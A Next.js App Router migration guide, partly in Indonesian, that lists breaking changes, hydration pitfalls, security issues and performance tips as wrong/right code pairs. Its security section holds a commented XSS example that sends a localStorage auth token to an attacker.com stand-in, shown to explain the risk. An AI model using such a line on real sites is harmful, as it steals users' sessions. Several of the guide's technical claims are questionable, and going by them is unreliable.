# BREAKING CHANGES & RISIKO MIGRASI

---

## 🚨 CRITICAL BREAKING CHANGES

### 1. Window API is Undefined in Server Components

**Symptom**: `ReferenceError: window is not defined`

**Cause**: Server Components run on Node.js (no window object)

**Solution**:
```typescript
// ❌ WRONG (Server Component)
export async function HomePage() {
  const width = window.innerWidth; // ❌ Breaks
}

// ✅ RIGHT (Client Component)
'use client';

export function HomePage() {
  const [width, setWidth] = useState(0);
  
  useEffect(() => {
    setWidth(window.innerWidth);
  }, []);
}
```

---

### 2. localStorage is Not Available at Build Time

**Symptom**: Build fails with `localStorage is not defined`

**Cause**: Next.js runs build on server (no browser APIs)

**Solution**:
```typescript
// ❌ WRONG (tries to access localStorage at build)
const theme = localStorage.getItem('theme');

// ✅ RIGHT (check if window exists)
const theme = typeof window !== 'undefined' 
  ? localStorage.getItem('theme') 
  : null;

// OR mark as 'use client'
'use client';
const theme = localStorage.getItem('theme');
```

---

### 3. useEffect Runs Twice in Development

**Symptom**: Fetch called twice, state set twice

**Cause**: React 18 strict mode (intentional for detecting bugs)

**Not a problem in**: Production build

**Solution**: Expected behavior, don't try to "fix" it

---

### 4. useRouter Changes

**Symptom**: `useRouter` doesn't work (wrong import)

**Cause**: Different useRouter in Pages Router vs App Router

**Solution**:
```typescript
// ❌ WRONG
import { useRouter } from 'next/router'; // ← Pages Router (old)

// ✅ RIGHT
import { useRouter } from 'next/navigation'; // ← App Router (new)
```

---

### 5. require() Doesn't Work in Client Components

**Symptom**: `Error: require is not defined`

**Cause**: Client components are bundled by browser (no CommonJS)

**Solution**:
```typescript
// ❌ WRONG (Client Component)
'use client';
const config = require('../config.json');

// ✅ RIGHT (Use import)
'use client';
import config from '../config.json';
```

---

### 6. Environment Variables Must Be Declared

**Symptom**: `process.env.MY_VAR` is undefined

**Cause**: Next.js only loads declared env vars

**Solution**:
```typescript
// Create env.ts
export const env = {
  SUPABASE_URL: process.env.NEXT_PUBLIC_SUPABASE_URL,
  SUPABASE_KEY: process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY,
  SECRET_KEY: process.env.SECRET_KEY, // Server-side only
};

// Use it
import { env } from '@/env';
const url = env.SUPABASE_URL;
```

---

### 7. Dynamic Components & Async Boundaries

**Symptom**: Hydration mismatch or infinite loading

**Cause**: Mixing async components with dynamic imports incorrectly

**Solution**:
```typescript
// ❌ WRONG
const DynamicChart = dynamic(() => import('./chart'));

export default async function Page() {
  const data = await fetchData();
  return <DynamicChart data={data} />; // ❌ Can't pass async data
}

// ✅ RIGHT
const DynamicChart = dynamic(() => import('./chart'));

function ChartWrapper({ data }) {
  return <DynamicChart data={data} />;
}

export default async function Page() {
  const data = await fetchData();
  return <ChartWrapper data={data} />;
}
```

---

## ⚠️ HYDRATION MISMATCHES

### What is Hydration Mismatch?

Server renders one HTML, client renders different HTML → Mismatch

### Common Causes

#### 1. Server uses different data than client

```typescript
// ❌ WRONG
export default function Component() {
  const [isMobile, setIsMobile] = useState(false);
  
  useEffect(() => {
    setIsMobile(window.innerWidth < 768);
  }, []);
  
  // On server: renders desktop version
  // On client: renders mobile version (after hydration)
  // = Mismatch!
  
  return isMobile ? <MobileLayout /> : <DesktopLayout />;
}

// ✅ RIGHT
'use client';

import { useEffect, useState } from 'react';

export default function Component() {
  const [isMobile, setIsMobile] = useState(false);
  const [mounted, setMounted] = useState(false);
  
  useEffect(() => {
    setMounted(true);
    setIsMobile(window.innerWidth < 768);
  }, []);
  
  if (!mounted) return <div className="invisible">...</div>; // Invisible placeholder
  
  return isMobile ? <MobileLayout /> : <DesktopLayout />;
}
```

#### 2. Using random values

```typescript
// ❌ WRONG
export default function Component() {
  return <div>{Math.random()}</div>; // Different on server & client
}

// ✅ RIGHT
'use client';

import { useId } from 'react';

export default function Component() {
  const id = useId(); // Stable across server & client
  return <div>{id}</div>;
}
```

#### 3. Using Date/Time that changes

```typescript
// ❌ WRONG
export default function Component() {
  return <div>{new Date().toISOString()}</div>; // Different every time
}

// ✅ RIGHT
export default async function Component() {
  const timestamp = new Date().toISOString();
  return <div>{timestamp}</div>; // Stable server value
}
```

---

## 🔐 SECURITY ISSUES

### 1. API Key Exposure

**Problem**:
```typescript
const API_KEY = "super-secret-key"; // ❌ Visible in browser!
```

**Solution**:
```typescript
// .env.local (never commit)
SECRET_API_KEY="super-secret-key"

// Use only in Server Actions
'use server';
const key = process.env.SECRET_API_KEY;
```

---

### 2. Auth Token in localStorage (XSS)

**Problem**:
```typescript
// Attacker can steal via XSS:
// document.querySelector('script').src = 'https://attacker.com?token=' + localStorage.getItem('auth')
```

**Solution**: Use HTTP-only cookies (built into Supabase middleware)

---

### 3. Client-Side Route Protection

**Problem**:
```typescript
// This can be bypassed!
if (!user) return <Navigate to="/login" />;
```

**Solution**: Use middleware (runs on server, can't be bypassed)

```typescript
// middleware.ts
if (!user) {
  return NextResponse.redirect(new URL('/login', request.url));
}
```

---

## 💥 PERFORMANCE PITFALLS

### 1. Too Many Server Renders

**Problem**: Every request triggers full page render

```typescript
// ❌ SLOW
export default async function Page() {
  const data = await fetch('...');
  return <div>{data}</div>;
}
// Every request = new fetch + render
```

**Solution**: Use caching

```typescript
// ✅ FAST
const fetchData = unstable_cache(
  async () => fetch('...'),
  ['data-key'],
  { revalidate: 3600 } // Cache 1 hour
);

export default async function Page() {
  const data = await fetchData();
  return <div>{data}</div>;
}
```

---

### 2. Not Using Suspense

**Problem**: Page blocks on slowest component

```typescript
// ❌ SLOW
export default async function Page() {
  const slow = await slowFetch(); // Blocks everything
  const fast = await fastFetch();
  return <div>{slow}{fast}</div>;
}
```

**Solution**: Use Suspense for streaming

```typescript
// ✅ FAST
export default function Page() {
  return (
    <div>
      <Suspense fallback={<Skeleton />}>
        <SlowComponent />
      </Suspense>
      <Suspense fallback={<Skeleton />}>
        <FastComponent />
      </Suspense>
    </div>
  );
}

async function SlowComponent() {
  const data = await slowFetch();
  return <div>{data}</div>;
}

async function FastComponent() {
  const data = await fastFetch();
  return <div>{data}</div>;
}
```

---

### 3. Fetching Too Much Data

**Problem**: Fetch all 10,000 products

```typescript
// ❌ SLOW & MEMORY
const { data: allProducts } = await supabase
  .from('plants')
  .select('*'); // 10,000 rows!

// ✅ FAST
const { data: products } = await supabase
  .from('plants')
  .select('*')
  .limit(20); // Only 20
```

---

## 🐛 DEBUGGING TIPS

### 1. Enable Debug Logging

```typescript
// next.config.js
module.exports = {
  logging: {
    fetches: {
      fullUrl: true,
    },
  },
};
```

### 2. Check Hydration Mismatch

```bash
# Run in browser console
document.querySelectorAll('[data-rsc]').forEach(el => console.log(el))
```

### 3. Check Server Logs

```bash
# During development
npm run dev
# Look for errors in terminal
```

### 4. Use Error Boundary

```typescript
// app/error.tsx
'use client';

export default function Error({ error, reset }) {
  return (
    <div>
      <h2>Something went wrong!</h2>
      <pre>{error.message}</pre>
      <button onClick={() => reset()}>Try again</button>
    </div>
  );
}
```

---

## 📋 VALIDATION CHECKLIST

- [ ] No `window` in server components
- [ ] No `localStorage` at build time
- [ ] No `require()` in client components
- [ ] All env vars declared
- [ ] No hydration mismatches (test with `npm run build && npm start`)
- [ ] Suspense for async boundaries
- [ ] Caching configured for ISR
- [ ] Auth middleware in place
- [ ] No hardcoded API keys
- [ ] Tested on production build locally

---

## ⏭️ NEXT STEP

Baca: `12-checklist-validasi.md` untuk QA checklist lengkap.

